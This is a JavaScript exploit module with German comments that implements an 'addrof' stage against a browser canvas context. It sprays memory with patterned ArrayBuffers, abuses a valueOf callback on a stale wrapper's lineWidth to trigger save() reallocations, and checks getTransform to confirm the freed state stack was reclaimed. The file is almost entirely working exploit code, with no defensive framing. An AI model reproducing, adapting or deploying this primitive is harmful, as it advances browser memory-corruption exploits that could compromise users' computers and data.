window.KerlapseAddrof = {
    leakAddress: async function(staleWrapper) {
        window.addLog('info', '[Addrof] Starte State-Stack Realloc Leak...');

        // 1. Speicher mit einem bekannten Muster fluten (ArrayBuffer)
        let spray = [];
        for(let i = 0; i < 1000; i++) {
            let ab = new ArrayBuffer(768);
            let dv = new Float64Array(ab);
            for(let j = 0; j < dv.length; j++) dv[j] = 1337.1337 + i + (j*0.001);
            spray.push(ab);
        }

        // 2. Den `valueOf`-Trick anwenden
        try {
            window.addLog('info', '[Addrof] Triggering realloc via valueOf...');
            staleWrapper.lineWidth = {
                valueOf: function() {
                    try {
                        // Wir rufen save() auf, um den Stack zu vergrößern
                        for(let k=0; k<128; k++) {
                            if (k % 10 === 0) {
                                window.addLog('dim', '[Addrof] save() iteration: ' + k);
                            }
                            staleWrapper.save();
                        }
                        window.addLog('info', '[Addrof] save() loop finished.');
                    } catch(e) {
                        window.addLog('error', '[Addrof] save() threw: ' + e);
                    }
                    return 42.4242;
                }
            };
        } catch(e) {
            window.addLog('error', '[Addrof] valueOf threw: ' + e);
        }

        // 3. Prüfen, ob der staleWrapper jetzt auf unseren AB-Spray zeigt
        try {
            window.addLog('info', '[Addrof] Reading getTransform...');
            let m = staleWrapper.getTransform();
            window.addLog('info', '[Addrof] Matrix gelesen: a=' + m.a);
            
            if (Math.abs(m.a - 1337.1337) < 0.1) {
                window.addLog('ok', '[Addrof] JACKPOT! AB-Spray hat den State-Stack übernommen.');
                return true;
            }
        } catch(e) {
            window.addLog('error', '[Addrof] getTransform threw: ' + e);
        }
        
        window.addLog('warn', '[Addrof] State-Stack Leak fehlgeschlagen.');
        return false;
    }
};
